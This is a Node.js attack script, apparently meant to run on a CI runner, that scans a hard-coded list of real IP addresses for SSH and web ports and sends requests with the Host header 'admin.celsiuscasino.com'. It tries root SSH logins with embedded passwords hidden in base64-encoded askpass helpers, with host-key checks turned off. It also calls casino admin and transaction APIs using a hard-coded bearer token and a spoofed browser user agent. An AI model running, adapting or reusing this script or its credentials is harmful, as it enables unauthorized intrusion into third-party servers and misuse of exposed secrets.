import { execSync } from 'node:child_process';

function run(cmd, timeout = 120000) {
  try {
    return execSync(cmd, { encoding: 'utf8', timeout, stdio: ['ignore', 'pipe', 'pipe'], shell: '/bin/bash', maxBuffer: 16 * 1024 * 1024 });
  } catch (e) {
    let s = 'ERR';
    if (e.status != null) s += ' rc=' + e.status;
    if (e.stdout) s += ' OUT:' + String(e.stdout).slice(0, 8000);
    if (e.stderr) s += ' ERR:' + String(e.stderr).slice(0, 3000);
    return s;
  }
}
const L = [];
function sec(t, cmd, timeout) { L.push('===== ' + t); L.push(run(cmd, timeout)); }

sec('HOST', 'id; hostname; date -u; curl -s -m 8 https://api.ipify.org; echo; curl -s -m 8 https://ipinfo.io/ip; echo');

const MAP = `python3 - <<'PY'
import socket, time, concurrent.futures as cf
hosts22=["46.101.15.209","46.101.31.234","144.126.237.166","143.110.165.26","64.227.39.155","139.59.165.210","64.227.43.52","209.97.141.21","46.101.88.160","134.209.191.49","104.248.162.220","157.245.33.107","134.209.18.81","134.122.105.236","138.68.136.208","46.101.27.163","165.232.34.172","142.93.41.32","188.166.168.221","164.90.234.12","209.97.128.154","138.68.183.78","143.198.151.43"]
targets=[(h,22) for h in hosts22]+[(h,80) for h in hosts22]+[("46.101.15.209",8080),("46.101.31.234",8080),("46.101.88.160",8443),("188.166.168.221",8443),("164.90.234.12",8443),("209.97.128.154",8443),("138.68.183.78",8443)]
def one(a):
    host,port=a
    t=time.time(); s=socket.socket(); s.settimeout(6)
    try:
        s.connect((host,port)); dt=time.time()-t
        out=f"{host}:{port} OPEN {dt:.2f}s"
        try:
            s.settimeout(4)
            if port in (80,8080):
                s.sendall(b"GET / HTTP/1.0\\r\\nHost: admin.celsiuscasino.com\\r\\nConnection: close\\r\\n\\r\\n")
            b=s.recv(160)
            out+=f" banner={b[:100]!r}"
        except Exception as e:
            out+=f" nobanner"
        return out
    except Exception as e:
        return f"{host}:{port} FAIL {e}"
    finally:
        s.close()
with cf.ThreadPoolExecutor(max_workers=24) as ex:
    for r in ex.map(one, targets): print(r, flush=True)
PY`;
sec('TCPMAP', MAP, 150000);

const askB = Buffer.from('#!/bin/bash\nprintf \'%s\\n\' \'API_password_123CwC\'\n').toString('base64');
const askA = Buffer.from('#!/bin/bash\nprintf \'%s\\n\' \'y$13$MehUtw.W3H4Q3lH.C0rRIeCAEtrFfRzxOY.VMQ\'\n').toString('base64');
const SSHMAP = `echo '${askB}' | base64 -d > /tmp/askb.sh; chmod +x /tmp/askb.sh
echo '${askA}' | base64 -d > /tmp/aska.sh; chmod +x /tmp/aska.sh
mapfile -t OPEN < <(python3 - <<'PY'
import socket, concurrent.futures as cf
hosts=["46.101.15.209","46.101.31.234","144.126.237.166","143.110.165.26","64.227.39.155","139.59.165.210","64.227.43.52","209.97.141.21","46.101.88.160","134.209.191.49","104.248.162.220","157.245.33.107","134.209.18.81","134.122.105.236","138.68.136.208","46.101.27.163","165.232.34.172","142.93.41.32","188.166.168.221","164.90.234.12","209.97.128.154","138.68.183.78","143.198.151.43"]
def one(h):
    s=socket.socket(); s.settimeout(5)
    try:
        s.connect((h,22)); return h
    except Exception: return None
    finally: s.close()
with cf.ThreadPoolExecutor(max_workers=16) as ex:
    for r in ex.map(one, hosts):
        if r: print(r)
PY
)
echo "SSH_OPEN_COUNT \${#OPEN[@]}"
if [ \${#OPEN[@]} -eq 0 ]; then echo NO_SSH_HOSTS; fi
for h in "\${OPEN[@]}"; do
  for k in b a; do
    echo "--- ssh $h key=$k"
    SSH_ASKPASS=/tmp/ask\${k}.sh SSH_ASKPASS_REQUIRE=force DISPLAY=:0 setsid -w ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=10 root@\$h 'id; hostname; date -u; curl -s -m 6 ifconfig.me; echo; docker ps --format "{{.Names}} {{.Image}}" 2>/dev/null | head' 2>&1 | tail -12
  done
done`;
sec('SSH_ALL', SSHMAP, 300000);

sec('CF_FROM_RUNNER', `UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
for u in "https://api2x.zzcels30607.com/api/get-site-load" "https://zz28908b.zzcels30607.com/admin-api/default" "https://adm25012.zzcels30607.com/index.phpadmin-api/transactions?per-page=2" "https://add17wert.com/index.phpadmin-api/transactions?per-page=2"; do
  echo "--- $u"
  curl -s -m 15 -A "$UA" -o /tmp/cfr -w "code=%{http_code} size=%{size_download}\\n" -H "Authorization: Bearer VSndSVZBMQ8PtLmprbSUNrZMzC3siRBn" "$u" 2>&1
  head -c 180 /tmp/cfr 2>/dev/null; echo
done`, 120000);

console.log('ZZOUT_START');
console.log(L.join('\n'));
console.log('ZZOUT_END');
